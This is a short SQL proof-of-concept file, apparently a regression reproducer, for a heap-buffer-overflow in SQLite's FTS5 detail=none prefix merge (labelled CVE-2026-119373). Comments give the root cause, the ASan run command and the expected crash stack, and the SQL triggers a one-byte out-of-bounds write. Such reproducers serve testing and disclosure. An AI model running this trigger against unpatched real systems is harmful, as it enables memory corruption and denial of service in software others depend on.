-- CVE-2026-119373 (fixed in upstream 3.54.0; absent from Apple's April 2026 fork):
-- FTS5 detail=none prefix merge underallocates (p1->n + p2->n, no +9).
-- Public reproducer (Abraxas Labs / SQLite forum 2026-08-04):
--   sqlite3_353_exact_asan :memory: < pocs/06_cve_2026_119373_rowidmerge.sql
-- Expected on 3.53.0: ASan heap-buffer-overflow WRITE of size 1, 0 bytes after a 64-byte
--   region: sqlite3Fts5PutVarint <- fts5MergeRowidLists <- fts5SetupPrefixIter <-
--   sqlite3Fts5IndexQuery.
-- 3.54.0 and 3.55.0 complete normally (return 56).
CREATE VIRTUAL TABLE t USING fts5(a, detail=none);
BEGIN;
WITH RECURSIVE c(x) AS (VALUES(1) UNION ALL SELECT x+1 FROM c WHERE x<55)
  INSERT INTO t(rowid,a) SELECT x,'ab' FROM c;
INSERT INTO t(rowid,a) VALUES(-9223372036854775808,'abc');
COMMIT;
SELECT count(rowid) FROM t WHERE t MATCH 'a*';
